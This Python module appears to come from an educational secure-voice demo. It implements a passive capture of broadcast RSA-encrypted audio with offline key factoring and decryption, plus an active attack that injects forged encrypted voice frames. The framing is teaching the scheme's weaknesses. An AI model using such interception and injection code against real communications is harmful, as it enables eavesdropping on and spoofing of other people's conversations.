"""
PC3 - Man-in-the-middle capture + offline RSA break.
============================================================================

After the attacker has cracked the Wi-Fi and joined the network (see
secvoice/attack/wifi_crack.py and net_scan.py), this class passively captures
the broadcast traffic: the receiver's public key and the sender's encrypted
audio frames. The sender and receiver IPs are learned from the packet sources.

Calling :meth:`decipher` runs the RSA cryptanalysis (factor n -> recover d ->
decrypt every captured frame) and returns the recovered PCM audio.
"""
from __future__ import annotations

import threading
import time

import config
from . import broadcast
from ..crypto import rsa_cipher
from ..crypto.rsa_cipher import RSAKey
from ..attack import rsa_crack


class MitmCapture:
    def __init__(self, on_status=None, on_key=None, on_frame=None):
        self.on_status = on_status or (lambda m: None)
        self.on_key = on_key or (lambda n, e, ip: None)
        self.on_frame = on_frame or (lambda seq, ip, n: None)
        self._stop = threading.Event()
        self._thread = None
        self.pub: RSAKey | None = None
        self.frames: dict[int, bytes] = {}
        self.sender_ip = None
        self.receiver_ip = None

    def start(self):
        self._stop.clear()
        self._thread = threading.Thread(target=self._run, name="MitmCapture", daemon=True)
        self._thread.start()

    def stop(self):
        self._stop.set()

    def join(self, t=None):
        if self._thread:
            self._thread.join(t)

    def _run(self):
        sock = None
        try:
            sock = broadcast.make_socket(bind=True)
            sock.settimeout(0.5)
            self.on_status(f"Capturing broadcast traffic on UDP :{config.PORT} ...")
            while not self._stop.is_set():
                try:
                    data, addr = sock.recvfrom(65535)
                except OSError:
                    continue
                if data[:1] == config.MSG_KEY:
                    n, e = broadcast.unpack_key(data)
                    if self.pub is None or self.pub.n != n:
                        self.pub = RSAKey(n, e)
                        self.receiver_ip = addr[0]
                        self.on_key(n, e, addr[0])
                elif data[:1] == config.MSG_AUD:
                    seq, ct = broadcast.unpack_aud(data)
                    self.frames[seq] = ct
                    self.sender_ip = addr[0]
                    self.on_frame(seq, addr[0], len(ct))
            self.on_status(f"Capture stopped. Public key: "
                           f"{'yes' if self.pub else 'no'}; frames: {len(self.frames)}.")
        except Exception as exc:                                 # noqa: BLE001
            if not self._stop.is_set():
                self.on_status(f"Capture error: {exc}")
        finally:
            if sock:
                try:
                    sock.close()
                except OSError:
                    pass

    # -- the attack -----------------------------------------------------------
    def decipher(self) -> tuple[bytes, dict]:
        """Factor the captured key and decrypt all captured frames in order."""
        if self.pub is None:
            raise RuntimeError("no public key captured yet")
        if not self.frames:
            raise RuntimeError("no encrypted frames captured yet")
        priv, info = rsa_crack.recover_private_key(self.pub)
        pcm = bytearray()
        for seq in sorted(self.frames):
            try:
                pcm += rsa_cipher.decrypt(self.frames[seq], priv)
            except Exception:
                pass
        info["frames"] = len(self.frames)
        return bytes(pcm), info


class ForgedBroadcaster:
    """ACTIVE attack: fabricate audio, encrypt it with the captured public key,
    and broadcast it so the receiver plays the attacker's content.

    This needs only the PUBLIC key (broadcast in the clear) - not the factored
    private key - which is the whole integrity/authentication lesson: nothing
    stops an outsider from injecting forged voice.
    """

    def __init__(self, pub: RSAKey, tamperer, on_status=None, on_frame=None):
        self.pub = pub
        self.tamperer = tamperer
        self.on_status = on_status or (lambda m: None)
        self.on_frame = on_frame or (lambda seq: None)
        self._stop = threading.Event()
        self._thread = None
        self.frames = 0

    def start(self):
        self._stop.clear()
        self._thread = threading.Thread(target=self._run, name="ForgedBroadcaster", daemon=True)
        self._thread.start()

    def stop(self):
        self._stop.set()

    def _run(self):
        sock = None
        try:
            sock = broadcast.make_socket(bind=False)
            dest = broadcast.broadcast_addr()
            period = config.FRAME_MS / 1000.0
            self.on_status("ACTIVE attack: broadcasting forged encrypted voice ...")
            seq = 0
            while not self._stop.is_set():
                frame = self.tamperer(seq)
                ct = rsa_cipher.encrypt(frame, self.pub)
                sock.sendto(broadcast.pack_aud(seq, ct), dest)
                seq += 1
                self.frames = seq
                self.on_frame(seq)
                self._stop.wait(period)
            self.on_status(f"Active attack stopped. Injected {self.frames} forged frames.")
        except Exception as exc:                                 # noqa: BLE001
            self.on_status(f"Inject error: {exc}")
        finally:
            if sock:
                try:
                    sock.close()
                except OSError:
                    pass
